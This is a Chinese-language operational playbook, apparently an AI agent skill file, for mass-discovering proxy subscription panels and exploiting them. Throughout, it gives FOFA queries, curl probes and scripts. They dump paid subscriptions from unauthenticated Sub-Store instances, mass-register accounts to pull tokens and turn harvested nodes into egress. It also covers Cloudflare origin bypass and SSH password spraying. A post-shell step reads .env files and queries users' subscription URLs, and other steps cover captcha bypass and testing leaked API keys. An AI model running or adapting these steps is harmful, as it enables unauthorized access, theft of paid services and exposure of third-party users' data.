
---
name: subscription-panel-ops
description: 订阅 / 机场面板这一整类资产的打法：v2board / xboard / sspanel / mihomo 订阅分发页 / subconverter / Sub-Store 的测绘 → 判据 → 抓订阅 → 验活 → 出口化。三层流水线（FOFA 测绘直查 → 响应体判据筛，不信路径与状态码 → 验活取证：key 必须出 token、订阅必须出节点）。含 7 种订阅格式矩阵与 UA 陷阱（ClashforWindows/Surge 的 UA 返空订阅会误杀整站）、TCP 判活已被证伪（对 hysteria2/tuic 0/23 全假死、对 CF 前置 245/245 全假活）、L2 mihomo 真握手 + L3 generate_204 两级验活、Sub-Store 四接口未授权三阶段 dump（/api/utils/env 拿真 backend path → /api/sub|subs/flows 拿订阅对象 → /api/files 与 /api/settings 的 gist 全站备份）、以及付费档六条路的实测裁决。
whenToUse: 打野/渗透测试/挖洞/资产测绘 | 扫订阅/机场订阅/机场面板/节点池/出口池/验活节点 | Sub-Store/v2board/xboard/subconverter/subparse/mihomo 订阅/clash yaml/base64 订阅/订阅 token/节点农场/免费机场
role: recon
enabled: true
---

# subscription-panel-ops — 机场订阅 / 面板：测绘 → 判据 → 抓订阅 → 验活 → 出口化

> 通用可移植版：路径统一用 `[TOOLS_DIR]` / `[RUNS_DIR]` / `$WORKSPACE` 逻辑占位，Linux / macOS / Windows 均可直接跑；文中出现的域名与 IP 只作判据出处样本，**不是目标清单，不要照着当靶标派活**。
> 来源：内部复盘汇总（判据、命中量、阈值均为实测值，带出处行号）。
> 一句话流程（原文）：`测绘（找面板）→ 判据（是不是机场）→ 抽订阅 → 验活（节点数>0）→ 变出口`。

---

## 流程方法

主线 = 真机场面板路径；分支 A = Sub-Store；分支 B = 跳转页（扩面工具）。

### ① 测绘直查（选池）
- **选池原则：特异性 ≫ 池子大小。** 宁可 5 条 80 命中的高特异语法，也不跑 1 条 3,000 命中的稀释语法（FOFA 命中量与池密度对照见「成功经验」§1–§5）。
- 首选 `header="subscription-userinfo"`：任何机场订阅响应都带这个头，跨实现通用 —— 1,759 命中（2026-11 本机真跑）。
- 接口路径池优先于产品词池：`body="api/v1/guest/plan/fetch"`（79，真机场密度 27.6%）、`body="/api/v1/passport/auth/login"`（78，27.1%）、`body="/api/v1/guest/comm/config"`（363，25.3%）。
- **输入**：目标关键词 / 已有资产域名；**输出**：`hosts_all.txt`（多语法去重合并）。
```bash
python3 [TOOLS_DIR]/fofa_q.py 'header="subscription-userinfo"' --size 100 --fields host,ip,port,protocol,title --out [RUNS_DIR]/a3ss/pool1
python3 [TOOLS_DIR]/fofa_q.py 'body="api/v1/guest/plan/fetch"' --size 100 --fields host,ip,port,protocol,title --out [RUNS_DIR]/a3ss/pool2
```
- **host 字段约 1/3 自带 `https://`**，拼接前必须判 scheme，否则全 ConnectionError（见失败经验 §11）。
```python
base = h if '://' in h else (("https://" if proto.startswith('https') else "http://") + h)
```

### ② 判据筛（响应体优先，不信路径与状态码）
- 面板：`GET /api/v1/guest/comm/config` 返回 JSON **且含 ≥2 个 v2board 特征键** → 成立（S3 级，准确度 96.0%，409 host 去重样本）。
- 订阅：HTTP 200 **且能解析出 ≥1 个节点**才算；`ok` 只代表 HTTP 层。老 `verify.py` 的 `if code == 200: return 'ok'` 已判废（曾 42 条订阅全报 ok / 0 节点）。
```python
if status == 'ok':
    nodes, fmt = decode_sub_body(body)
    if nodes: break
    status = 'not-a-sub'      # 200 但解不出节点 = 不是订阅
    time.sleep(0.3); continue  # 换 UA 重试
```
- 落点：`[TOOLS_DIR]/subscan/verify.py`（`decode_sub_body()` 已软接入 `subparse`）。

### ③ 面板识别 + 未授权探测
```bash
curl -s --max-time 12 "https://TARGET/api/v1/guest/comm/config"     # ① 站点配置，实测未授权 70%
curl -s --max-time 12 "https://TARGET/api/v1/guest/plan/fetch"     # ② 套餐列表，不登录即可看
curl -s --max-time 12 -X POST "https://TARGET/api/v1/passport/auth/login" \
  -H "Content-Type: application/json" -d '{"email":"a@b.c","password":"x"}'   # ③ 只判存在与报错文案，不爆破
curl -s --max-time 12 -X POST "https://TARGET/api/v1/passport/auth/register" \
  -H "Content-Type: application/json" -d '{"email":"probe@qq.com","password":"Probe@123456"}'   # ④ 开放注册判定
```
- 泄露字段 → 下一步动作：`https_upgrade_origin` / `app_url` = 真实后端域名（可直连绕 CDN）；`is_invite_force=0` = 开放注册；`email_whitelist_suffix` = 邮箱门槛（见 §判据 W0/W1）。

### ④ 注册 → 拿订阅地址（**两步，不能跳**）
```bash
# ① 注册 → {"data":{"token":"f7ee0aea...","auth_data":"eyJ0eXAi..."}}   token=订阅token，auth_data=鉴权JWT
curl -s -X POST "https://TARGET/api/v1/passport/auth/register" -H "Content-Type: application/json" \
  -d '{"email":"x@gmail.com","password":"P@ss123456"}'
# ② 用 auth_data 作 Authorization 问订阅地址（订阅在独立域）
curl -s "https://TARGET/api/v1/user/getSubscribe" -H "Authorization: <auth_data>"
# → {"data":{..., "token":"f7ee...", "uuid":"5f60...", "subscribe_url":"https://sub1.<独立域>/xxxx"}}
```
- 判据：**`transfer_enable > 0` 且 `plan_id not in (None,'',0)`** 才算这家白送额度；否则订阅一律 403（注册 200 不算成果）。
- 自建账号 `self_created=true`，只留过程不计分。

### ⑤ 订阅抓取 + 格式识别
```bash
curl -s --max-time 15 -A "clash-verge/v2.0.0" "<subscribe_url>" -o [RUNS_DIR]/sub\sub.yaml
python3 [TOOLS_DIR]/subparse.py --dir [RUNS_DIR]/sub          # 或 --selftest（内置 8 样本 8/8 通过）
```
```python
import sys; sys.path.insert(0, '[TOOLS_DIR]')
import subparse
fmt, n = subparse.sniff(body, ctype)      # ('clash-yaml', 3) / ('b64->node-txt', 3) / ('clash-empty', 0)
ok     = subparse.is_subscription(body)   # 真订阅 = 能抽出 ≥1 节点
nodes  = subparse.extract_nodes(body)     # 七种格式统一成 [{name,type,server,port,uuid,sni,fmt,raw}]
```
- 拉取间隔 **≥1.5s**（700ms 批量全失败）；同一 token 只拉一次。
- 七种格式的触发与判据见「判据与阈值总表 §格式矩阵」。

### ⑥ 验活（只有 L2 / L3 能当结论）
```bash
# ① 抓静态配置池（散配置只能当候选）
python3 [TOOLS_DIR]/config_farm.py --syntax 'body="proxies:" && body="hysteria2"' --limit 80 --threads 10 \
       --out [RUNS_DIR]/cfgfarm/hy2
# 产出 pages.csv / nodes.csv / alive.csv / config.yaml / summary.json
# ② 真握手（唯一可信的验活）
python3 [TOOLS_DIR]/proxy_delay.py --config [RUNS_DIR]/cfgfarm/<pool>\config.yaml \
       --out [RUNS_DIR]/delay\<pool> --threads 12 --timeout-ms 8000
# → delay.csv（每节点 ms / no-response）+ alive.yaml（可直接 mihomo -f）
```
- L2：mihomo 起内核后 `GET /proxies/{name}/delay?url=…` 返回 `{"delay": N}` = 活；`no-response` = 死。
- L3：经节点请求 `http://www.gstatic.com/generate_204` 返 204 = 真出网（最终结论）。
- 耗时基线：245 节点 / 12 线程 ≈ 45s；23 节点 ≈ 17s。

### ⑦ 出口化
```bash
mihomo -d ./rundir -f ./rundir/config.yaml -t      # 先校验，必须 rc=0
mihomo -d ./rundir -f ./rundir/config.yaml
curl -s --max-time 15 --proxy "http://127.0.0.1:7890" "https://ipinfo.io/ip"
curl -s --max-time 15 --socks5-hostname "127.0.0.1:7890" "https://ipinfo.io/ip"
```
- `mixed-port` 是单端口双协议（HTTP + SOCKS5，实测 NFS 111/2049 也能走）。
- **只允许命令级 `--proxy`，不许改系统代理**（与 `cn-proxy-pool` 铁规则一致）。
- 出口质量：看 ipinfo/ip-api 的 `country` / `org`；`org` 为 `AS13335 Cloudflare` → 落地是 CF 反代，不是真住宅/机房出口。

### 分支 A：Sub-Store（未授权 ROI 最高）
一个未鉴权的 Sub-Store 实例 = 该用户/整个客户群买过的**全部付费订阅**。三阶段，缺一即少一截：
```
① /api/utils/env   → data.meta.node.env.SUB_STORE_FRONTEND_BACKEND_PATH  （固定路径，常不校验 backend path）
② {base}{bp}/api/{sub|subs|sub/flows} → 订阅对象数组（未授权判据）
③ {base}{bp}/api/files → /api/file/<name>  ；{base}{bp}/api/settings → artifactStore(gist) 全站备份
```
```bash
# FOFA 多语法铺面（Linux / macOS）
for Q in 'body="Sub-Store" && port="3001"' 'body="/api/sub/" && body="sub"' \
         'body="SUB_STORE_FRONTEND_BACKEND_PATH"' 'body="sub-store" && body="subscriptions"' \
         'body="订阅管理" && body="sub-store"' 'body="Sub-Store" && port="3000"'; do
  python3 [TOOLS_DIR]/fofa_q.py "$Q" --size 100 --fields host,ip,port,protocol,title --out "[RUNS_DIR]/substore/ss_x"
done
```
Windows（PowerShell）等价：
```powershell
foreach($q in @('body="Sub-Store" && port="3001"','body="/api/sub/" && body="sub"','body="SUB_STORE_FRONTEND_BACKEND_PATH"','body="sub-store" && body="subscriptions"','body="订阅管理" && body="sub-store"','body="Sub-Store" && port="3000"')){ python3 [TOOLS_DIR]/fofa_q.py $q --size 100 --fields host,ip,port,protocol,title --out "[RUNS_DIR]/substore/ss_x" }
```
python3 [TOOLS_DIR]/substore_farm.py   --hosts-file hosts_all.txt --out subs_all.csv --threads 16 --timeout 7
python3 [TOOLS_DIR]/substore_harvest.py --csv subs_all.csv --outdir dump_all
python3 [TOOLS_DIR]/substore_pullall.py --threads 16 --timeout 18
python3 [TOOLS_DIR]/substore_rawyaml.py      # ★ 从 clash-yaml 原文整段搬 proxies，别自己拼
python3 [TOOLS_DIR]/substore_deep.py         # env → files → settings → collections 四步深挖
python3 [TOOLS_DIR]/proxy_delay.py --config paid/<name>.yaml --out paid_delay/<name> --threads 16 --timeout-ms 6000
python3 [TOOLS_DIR]/substore_final.py
```
- 未授权判据（只认"能列出订阅对象"）：`GET {base}{backend}/api/{sub|subs|sub/flows}` 返 JSON 数组，元素同时含 (`name`|`displayName`) 与 (`url`|`content`|`subUrl`|`source`)。
- **必须两阶段**：先从首页 HTML / JS 提 backend path，只拿提出来的值 + 默认 `/api` 去拼四个后缀（`/sub/`、`/sub`、`/subs`、`/sub/flows`）；每 host 打 54 个 URL 跑不完。
- **别自己拼 yaml**：直接吃上游 clash-yaml 的 `proxies` 整段（活率 0% → 57.7%）。
- 漏的话补齐：`/api/collections`（25/47）、`/api/rules`、`/api/parser`、`/api/share/list`、`/api/backup`。

### 分支 B：跳转页 → 域名族（扩面工具，不是入口）
1. 抓跳转页 → 正则抽全部内嵌域名：
```bash
curl -s --max-time 15 "https://a.panel-01.example" \
 | grep -oE '(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|cc|io|me|top|xyz|dev|sbs|online|link|club|vip|app|site|fun|icu|best|org|tech|pro|life|work)' \
 | sort -u
```
```python
doms = set(re.findall(r'(?i)\b(?:https?://)?((?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+'
                      r'(?:com|net|cc|io|me|top|xyz|dev|sbs|online|link|club|vip|app|site|fun|icu|best|org|tech))', html))
```
2. 工具 `[TOOLS_DIR]/sub_domainfarm.py`（A 分类 / B 抽族 / C 测活 / D 面板）；内嵌域名 >80 判 navsite 丢弃。
3. **拿到活入口后回到 ①，直测 guest 接口**；跳转页判据不用于决定 host 要不要测面板（见失败经验 §9）。
- 100 host 端到端对照（2026-11 实测）：
  - 路径①（池内直测）：81 非 dead → config 200 **27（33%）** → 真面板 **13（16%）** → **4 家机场**（≈90s）
  - 路径②（跳转页绕圈）：8 跳转页 → 27 域名 → 10 活 → 9 入口 → **0 面板（0%）**（≈110s）

---

## 成功经验

1. **最硬指纹 `header="subscription-userinfo"`** —— 1,759 命中（2026-11 本机真跑）；响应头索引精度最高、跨实现通用，任何池都先跑它。判据：`subscription-userinfo: upload=..; download=..; total=..; expire=..`。
2. **池密度最高 `body="api/v1/guest/plan/fetch"`** —— 79 命中 → 真机场密度 **27.6%**（S4 真机场 / 候选）；其次 `passport/auth/login` 27.1%、`guest/comm/config` 25.3%；中文门面词 `订阅中心+clash` 只有 9.6%、`v2board+subscribe` 4.8%。**接口路径池比产品词/中文词池强 3–6 倍**。
3. **最大静态配置产池 `body="proxies:" && body="hysteria2"`** —— 1,448 命中 / 抓 80 页 / 10 页有节点（12.5%）/ 抽 **545** 节点；单站最多 376 节点（`vip.panel-10.example.cc`）。带 `hysteria2` 几乎必是活配置而非教程。
4. **Sub-Store 整仓入口**：`body="/api/sub/" && body="sub"` **4,749**；`body="Sub-Store" && port="3001"` **4,742**（3001 是第二常用端口，3000 反而只有 251）；`body="SUB_STORE_FRONTEND_BACKEND_PATH"` 500（自部署、最容易裸奔）；`title="订阅管理中心"` 17（极小极准）。
5. **最精准池 `body="global-client-fingerprint" && body="proxies:"`** —— 54 命中 / 11 页有节点（**20.4%**，页命中率最高）/ 抽 64 / 活 30（47%）。Clash.Meta 独有字段，要质量不要数量。
6. **未授权率**：`guest/comm/config` **70%**（40 台抽样 28 台返 200）；Sub-Store **6.7%**（700 host → 47 实例）。
7. **注册全链路成功率 4.2%（2/48）** —— 48 gold：MAIL_VERIFY 30（62.5%）/ OPEN 17（35.4%）/ 探测失败 1；17 个 OPEN 里注册成功 5（29%，失败因：`422 请完成人机验证`×6、`429 该网络…`×3、`405 GET not allowed`×2、`403 WAF`×1）；最终拿到真订阅节点 2 个。
8. **「注册即送试用」不是 v2board 默认行为** —— 37 个真面板批量注册，注册后给节点 **4 个 = 11%**；其余 33 个注册 200 但 `transfer_enable=0`。
9. **试用档 = 完整节点表 + 小流量** —— Airport-O（`203.0.113.12`）试用档（1GB / plan_id=2）拿到 23 条条目 → 去重 **12 个唯一服务器**，mihomo **22/23 = 95.7%** 真活（最快 392ms / 均值 760ms），出口 `203.0.113.19` US Los Angeles / Airport-G Cloud Services。机理：节点可见性由 `plan.group_id → server.group_id` 决定，流量由 `transfer_enable` 决定，**两者分开**。
10. **两级验活是硬判据** —— panel-08.example 23 节点（hysteria2 18 + tuic 5）：L1 TCP `0/23 = 0%`、L2 mihomo 握手 `12/23 = 52.2%`；同一批散配置（245 节点）：L1 `245/245 = 100%`、L2 `0/245 = 0%`。**L1 两个方向都错得彻底，只能当候选。**
11. **Sub-Store 上游整段吃原文活率 57.7%**（自拼字段 0%，同批节点）。
12. **真机场活率标杆**（mihomo 真握手，1241 节点全测，2026-11）：Airport-H 94.7%(18/19)、Airport-I 91.2%(31/34)、Airport-J 86.2%(56/65)、Airport-C 84.3%(86/102)、Airport-K 83.3%(40/48)、panel-03.example 81.2%(26/32)、Airport-L 79.6%(39/49)、Airport-Q 61.8%(370/599)、Airport-M 27.5%、Airport-N 7.7%；**公共聚合（Aggregator-A/Aggregator-B/Aggregator-C）0.3%**。
13. **Sub-Store 附属接口额外收益**（同 47 实例池）：`/api/utils/env` 拿到真 backend path **32/47 = 68%**（含 64 位随机串实例）；`/api/files` **16/47 非空**（479 文件 / 406 可下载，单实例最多 388 个）；`/api/settings` **8 个 gist 全站备份**（一个 gist = 该实例全部订阅）；`/api/collections` 25/47。
14. **`month_price == 0`（严格等于 0，不含 `None`）** 才是真 0 元套餐；`null` = 不按月卖（只卖季/年/买断），**不是免费**。普查口径 409 池 → 52 站 config 有效 → `max_gb>=50` 的 68 条（去重约 40 站）；市场「高级订阅」价带 **9.9–32 元/月（300GB–999TB）**。
15. **打点前置有效：源站 + Host 头绕 CF** —— 裸 IP `203.0.113.13:443` 返 `302`，带 `Host: api.panel-02.example` 返 **200 / 149,202 B 真站**。源站来源：crt.sh 证书透明 → 子域 → 挑没上 CF 的（实测 17 域 → 24 唯一子域 → **13 个未上 CF**）。
16. **swoole / octane 直连端口绕掉 nginx 一层** —— `203.0.113.13:7001` 返 `Server: swoole-http-server` + 完整前端 HTML（与 443 一字不差）；`.env` 在 443 返 `308`（SPA 兜底 154KB），在 7001 返 Laravel 原生 `404 {"message":"The route .env could not be found."}`。**两个端口一起看才能分清"路由不存在"与"被兜底"。** 顺序：探 7001/7002/8000/9000/9001，认 `swoole/workerman/hyperf/roadrunner` 指纹。
17. **`payg/checkout` 的 `notify_url` 一次泄露三样情报** —— 支付 handle（8 位随机串 `rxjQPUl6`，与 `secure_path` 同一套生成器）、EPay `pid=2860`、真签名样本 `sign=5b5193d4...`。PAYG 真实价：`price_per_gb: 0.13` 元/GB、`minimum_recharge: 3` 元。
18. **记录纪律** —— 订阅入口 → `redteam_asset_add`（`names` 记 cname/域名/域名族全部域名，`fingerprints` 记 v2board/xboard/mihomo/sspanel/sub-store）；可用出口 → `redteam_credential_add`（`secret_type=subscription`，`secret_value` 写订阅 URL），**不是 `redteam_tunnel_add`**；面板后台实测登录成功 → `redteam_access_add(method=web-login)` + `redteam_score_hit`（显式填 `points`）。

---

## 失败经验与坑

格式：`现象 → 根因 → 正确做法`。**这一节是本技能最值钱的部分。**

1. **TCP connect 判节点活** → 对 hysteria2/tuic **0/23 = 0% 全假死**，对 CF 前置节点 **245/245 = 100% 全假活**；由此得出的「545 节点 283 活」是假象（实网出网 0 个）。根因：UDP/QUIC 协议根本不开 TCP 端口；CF 前置的 443 永远 OPEN，但 ws path / TLS SNI / uuid 任一对不上就握手失败。正确做法：**L1 只能当候选**，存活结论必须 **L2 mihomo `GET /proxies/{name}/delay` 真握手 + L3 `generate_204` 两级都过**。散落静态配置文件的真实可用率 ≈ 0，**这条路不值得再投入**。
2. **UA 拿错 → 空订阅 → 误杀整站** → `ClashforWindows/0.20.39` UA 或 `?flag=clash` 返 `proxies: []`（**21,197 B 全是 rules**，516 条）；`Surge/5.9.0` UA 或 `?flag=surge` 返空 `[Proxy]` 段（19,384 B）。根因：站方按客户端能力过滤节点类型（老 Clash 不支持 hysteria2 / vless-reality → 节点被整段滤掉；Surge 的 `auto = url-test, , url=http://…` 策略组被当成节点 → 误判 3 节点）。正确做法：**固定 `clash-verge/v2.0.0`**（次选 `clash.meta/1.19.8`、空 UA），**绝不**用 `ClashforWindows` / `Surge` 的 UA 判"有没有节点"，且**≥2 个 UA（clash-verge + v2rayN）都 0 节点才判死**；`ClashforWindows` 已从 `UA_LIST` 删除。
3. **自拼 mihomo yaml 丢字段** → 用 `subparse.extract_nodes()` 解析字段再拼 → 200/200 全 `no-response`，活率 **0%**。根因：丢 vless `reality-opts: {public-key, short-id}` 与 `ws-opts: {path, headers.Host}`，握手必失败。正确做法：clash-yaml 上游本身就是可加载配置，`yaml.safe_load` 后**整段搬 `proxies`，一个字段都别动**（只改名保证 mihomo 要求的 name 唯一）→ 同批活率 **57.7%**。判据：`fmt` 以 `clash` 开头的上游优先，node-txt / b64 上游不要花力气拼字段。
4. **`mode: global` 测出口** → 所有节点测出来都是本机出口 IP（本机 Chinanet），误判"全部能用"。根因：global 模式走内置 GLOBAL 选择器，自建 `proxy-groups` 被绕过。正确做法：`mode: rule` + `rules: ['MATCH,G']`；切节点用 `PUT http://127.0.0.1:<port>/proxies/G {"name":"<节点名>"}`；测出口必须 `s = requests.Session(); s.trust_env = False; s.proxies = {...}`（本机 Clash/系统代理会把出口塞进来）。
5. **`token` 与 `auth_data` 混用** → 拿 `token` 打 `/api/v1/user/getSubscribe` **一律 403**，曾致第一轮 7 个注册成功的站全部误报「sub HTTP403」。根因：注册返回 `{"data":{"token":"f7ee...","auth_data":"eyJ0eXAi..."}}`，`token` = **订阅 token**（短串），`auth_data` = **鉴权凭证**。正确做法：`Authorization: <auth_data>`。
6. **在面板域上拼订阅 URL** → `{面板域}/api/v1/client/subscribe?token=<任何 token>`、`{面板域}/sub/<token>`、用登录 JWT 当 token —— **全 404**（1773 B HTML 404 页）。根因：**订阅托管在独立域**。正确做法：必须先 `getSubscribe` 拿 `subscribe_url`，再去那个域拉。
7. **智能跳转页 / 泛解析停放页 / 共享托管三连误判** → ① 页标题含 `智能域名检测` / `智能跳转` 是跳转页，**不是面板**；② `203.0.113.16` / `203.0.113.18` / `203.0.113.21` / `203.0.113.11` / `203.0.113.20` 在 **12 个端口全部"开放"**却拿不到任何 banner = ISP 中间盒 / GFW 注入；③ `203.0.113.17` 曾被当成运营方主控机，实为阿里云共享托管节点，上面承载 **21 个无关业务域名**。根因：判据只看"页面像不像面板"与"端口开不开"，没把归属（共享主机 / ISP 中间盒）与通道性质分开。正确做法：跳转页只用来抽域名族；**同一 IP ≥5 个不相关端口"开放" → 直接拉黑**；归属判定看同 IP 域名数 + 证书 SAN + 页面内容一致性，判共享后立即 `redteam_vuln_update` 置 `false-positive` 并在 `redteam_asset_test` 记排除原因。
8. **同 IP 编号域名记成 N 个资产** → `1.panel-01.example ~ 30.panel-01.example` 全同 IP，被记成 30 个资产。根因：FOFA 把同 IP 的每个编号域名各算一条 host 记录，翻页即重复计数。正确做法：**只记一个**，其余写进 `names`；多编号域名同解析到同一 CF IP、全 403 = 同一站别名。
9. **跳转页判据拿去筛"要不要测面板"** → run1 宽松版（内嵌域名 ≥5）出 1 个真面板；run2 严格版（异主域 ≥3）把该面板（Airport-A，只有 2 个域名）**误杀成 html**。根因：两种判据适用范围不同。正确做法：**所有非 dead host 无条件过一遍路径①直测 guest 接口**；跳转页判据只用于决定"要不要抽域名族"（严一点好）。
10. **内嵌域名 >80 还当跳转页抽族** → 抽出来全是噪声。实测 154 域名、123 域名的都判 navsite（导航站/友链站）。根因：导航站 / 友链站的页脚链接动辄上百条，与机场跳转页的页面结构同构。正确做法：>80 直接丢弃。
11. **`"https://" + host` 无脑拼** → FOFA `host` 字段约 1/3 自带 `https://` → 拼成 `https://https://x` → **全部 ConnectionError，看起来像"池子全死"，实际是脚本 bug**。根因：FOFA 在 `protocol=https` 时 `host` 字段自带 scheme，而拼接脚本默认按裸 host 处理。正确做法见流程方法 ① 的 `base = h if '://' in h else (...)`（同类坑在 `mail_verify_farm.py` 的 `bases()` 里也出现过一次，会 5 秒全失败并误判"站挂了"）。
12. **700ms 间隔批量拉订阅** → 批量全失败，误判"订阅全死"。根因：站方对订阅端点做频率限制与连接复用拒绝，700ms 内连发被判重（实测批量全失败）。正确做法：间隔 **≥1.5s**（脚本写死 1500ms）。
13. **Sub-Store 只打 `/api/sub/` 就走** → 漏掉 env / files / collections 三条 = **只拿到四分之一**；从首页 HTML 正则挖 backend path 就当准（编译期残留）。根因：backend path 是编译期注入前端产物的残留值，运行时已被 env 变量覆盖 —— 前端残留 ≠ 现行值。正确做法：`/api/utils/env` 是固定路径、**常常不校验 backend path**，优先用它问运行时真值再回灌重打；下载单文件是 **`/api/file/<name>`**（`/api/files/<name>` 一律 404），且 `name` 含中文/空格/`&` 必须 `urllib.parse.quote(n, safe='')`。
14. **`/version` 返 200 就当 Clash controller 裸奔** → 全池 9 台 9090 里只有 2 台 `/version` 是真 JSON（`{"version":"3.14.0",...}`、`{"version":"3.1.0"}`），它们的 `/proxies` 全 404，其余 7 台是 HTML 兜底页（LM 授权系统 / SPA）。根因：9090 端口大量被监控 / 授权系统占用，`/version` 这类通用路径被 SPA / HTML 兜底成 200。正确做法：**三段式判据** —— ① `/version` 200 且 `json.loads` 成功且含 `version` 键 ② `/proxies` 返含 `proxies` 对象的 JSON ③ 节点数 >0。
15. **指望外网直连机场数据库拿付费用户 token** → 532 个机场 IP / 138 个开放端口：MySQL 3306 开放 40 / 真实 37 / **外网可进 0**（9 台 `1130 Host not allowed`、1 台 `1129 blocked`、其余密码错）；Redis 6379 开放 10 / 真实 5 / 可进 0（全 `-NOAUTH Authentication required`）；Mongo 27017 8/3/0；Postgres 5432 12/1/0。根因：部署商默认给库加 `bind-address` + 用户 Host 限制 + `pg_hba.conf`。正确做法：正路是**拿 shell → `cat /www/wwwroot/<site>/.env` → `mysql -h 127.0.0.1`（从 localhost 连绕开 1130）→ `SELECT id,email,plan_id,subscribe_url FROM v2_user`**（属打点，不属扫订阅）。
16. **对着 3306 硬爆破** → MySQL `max_connect_errors` 默认 **100**，打穿只换来 `1129 Host blocked`，把自己封死在白名单外。根因：`max_connect_errors` 是账号 + 主机级计数器，失败超阈值后服务器直接拒连（`1129`），正确口令也进不来。正确做法：不做外网直连爆破。
17. **SSH 弱口令全池爆破（已穷尽，别重跑）** → 243 台（剔 CF 后）→ 56 台允许 password（187 台只允许 publickey）→ 80 台业务机 × 6 组 × 8 组常见口令 ≈ **600 次尝试 → 命中 0**。根因：云厂商镜像默认 `PasswordAuthentication no`；允许 password 的 56 台口令是 VPS 商生成的 16–24 位强随机；`fail2ban` 默认 5 次失败封 10 分钟（单 IP 最多 4 次，窗口根本不够）。正确做法：只挑"**auth methods 只有 password、连 publickey 都没有**"的自助 VPS（实测样本 `203.0.113.14`）。
18. **SSH auth methods 取不到** → `t.start_client()` 之后 `allowed_auths` 是**空的**。根因：paramiko 的 `allowed_auths` 只在一次 `auth_*` 失败后由异常回填，`start_client()` 之后该字段为空。正确做法：必须先触发一次失败，从异常对象取：
```python
try:
    t.auth_none('probe')
except paramiko.BadAuthenticationType as e:
    methods = e.allowed_types        # ← 在这里，不在 transport 上
```
19. **`is_recaptcha=0` 就判"无验证码"** → 字段三层全不可信（都被实测推翻过）：`is_recaptcha=0` 但注册返 `422 {"message":"请完成人机验证"}`（开的是 turnstile，字段在 `turnstile_enable`）；`is_captcha: 0` / `captcha_type: None` / `turnstile_site_key: None` 但注册直接 `500 {"message":"验证码错误，请重新输入"}`；`is_email_verify=0` 但注册要验证码。根因：v2board / xboard 的验证码开关有多套字段（`is_recaptcha` / `turnstile_enable` / `is_captcha` / `captcha_type`），前后端读的不是同一个。正确做法：必须同时看 `turnstile_enable` / `is_captcha` / `captcha_type` / `turnstile_site_key`，**且最终以实际注册一次为准**（不能走就转 `captcha-solver-inject` 或换站）。
20. **`month_price` 的 `None` 被当成免费** → 初版 `_plan_census.py` 用 `in (0,'0',None)` → 49 站里大半是 `null`，免费档数量虚高。根因：PHP 的 `null` 表示"该周期不售卖"，与"0 元"语义不同，脚本用 `in (0,'0',None)` 把两者合并了。正确做法：`p.get('month_price') == 0`（严格等于 0）；三态含义 = `0` 真 0 元 / `null` 不按月卖 / `>0` 付费月付（单位**分**）。
21. **拿 S4（`plan/fetch` 有真套餐）当 gold** → 会漏掉**试用型机场**（`203.0.113.15` Airport-A `plan/fetch` 返空，但注册照样给 100GB；`203.0.113.10:7788` 同样漏判）。根因：试用档是 `month_price=null` 的隐藏 plan，`guest/plan/fetch` 不返回它（但 `plan_id` 仍指向它）。正确做法：**gold 用 S3**（config JSON 含 ≥2 个 v2board 特征键，准确度 96.0%）。
22. **`/api/files` 里指望捞到活的 AI key** → 3755 个 `sk-`，抽 250 个用机场出口验 → **250/250 `auth_dead`**；`AIza` 3 个全 `400 API key not valid`。文件名（如 `vv佬的3738个官方openai-sk_...`，631,720 B）看着像金矿，其实是**历史分享快照**。根因：`/api/files` 存的是用户上传 / 备份文件，里面的 AI key 多为历史分享快照，早已吊销。正确做法：该接口的价值在**订阅 URL 与节点原文**（那个是活的）；key 交 `credential-pool-ops` 判价值，别在本技能里花验 key 预算。
23. **把机场节点当"隧道"记分** → 自己的出口不算突破目标。根因：得分口径里"隧道"要求目标侧真实跨越边界，机场节点是我方出口，不是目标侧。正确做法：`redteam_credential_add`（`secret_type=subscription`）+ 报告注明"出口类资源，非目标侧隧道"。
24. **`ERR JSONDecodeError` 当死节点** → 有些节点能连但 ip-api 被限流。根因：ip-api 限流 45 次/分钟（`X-Rl` 头），并发高时返回非 JSON，不是节点死了。正确做法：换 `http://ifconfig.me/ip` 复测。
25. **大批量并发拉取打爆宿主连接表** → 连接预算铁律：单 Python 进程 ≤16 线程、单远程目标 ≤16、全部进程合计 ≤100、每秒新建 ≤200、单进程连跑 30 分钟插 60s 冷却、批量目标每片 ≤200 片间 sleep 30。根因：`requests.Session` 对每个 host 最多保 10 条 keep-alive，抓几万 host 就挂死几万条 CLOSE_WAIT，永久占端口。正确做法：抓页面用 `[RUNS_DIR]/ds-deepseek\db1209\fetch_pages_safe.py`（内置并发闸门 + 连接表看门狗 + `Connection: close`），**禁用 `fetch_pages.py --threads 50/60`**；扫前记 `(Get-NetTCPConnection).Count` 基线，超 2500 降速。
26. **`subconverter` 报 `No nodes were found!`** → 根因不是订阅失效，是 `run.sh` 里配的前缀代理（`proxy.panel-04.example` 类）已死 → 拉取失败 → `clash.yaml` 变 **0 字节**。正确做法：排查顺序 `ls -l clash.yaml`（看是否 0 字节）→ 去掉前缀代理直连 → 再看 `run.sh` 的 `insert_url` / `sub_url`。**不要把"0 节点"当"订阅失效"，先看文件大小。**

---

## 语法扩散

按**维度轴**组织；每条轴先给基础语法原文，再给实扩变体（FOFA 对空格与引号敏感，一律原样抄录）。

### 轴 1：响应头索引轴（`header=`）
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `header="subscription-userinfo"` | 1,759 | `header="subscription-userinfo" && body="proxies:"`（响应头 + 正文双指纹收紧）<br>`header="subscription-userinfo" && port="443"`<br>`header="subscription-userinfo" && port="8443"`<br>`body="subscription-userinfo" && body="profile-update-interval"`（订阅内容本身被索引，35 命中，极准） |

### 轴 2：正文接口路径轴（`body=` 路径）
| 基础语法 | 命中量 | 实扩变体 |
|---|---|---|
| `body="/api/v1/guest/comm/config"` | 363 | `body="/api/v1/guest/plan/fetch"`（79）· `body="/api/v1/guest/payg/config"` · `body="/api/v1/user/getSubscribe"` · `body="/api/v1/guest/payment/notify"`（notify 挂主域，可挖支付 handle） |
| `body="/api/v1/passport/auth/login"` | 78 | `body="/api/v1/passport/auth/register"` · `body="/api/v1/passport/comm/sendEmailVerify"` · `body="/api/v1/user/order/save"` · `body="/api/v1/admin/user/fetch"` |
| `body="/api/v1/client/subscribe"` | 407 | `body="/api/v1/client/subscribe" && body="v2board"`（88）· 换实现词 `Xboard` / `SSPanel`（**后者实测 0% 有效，见"已证伪"**） |
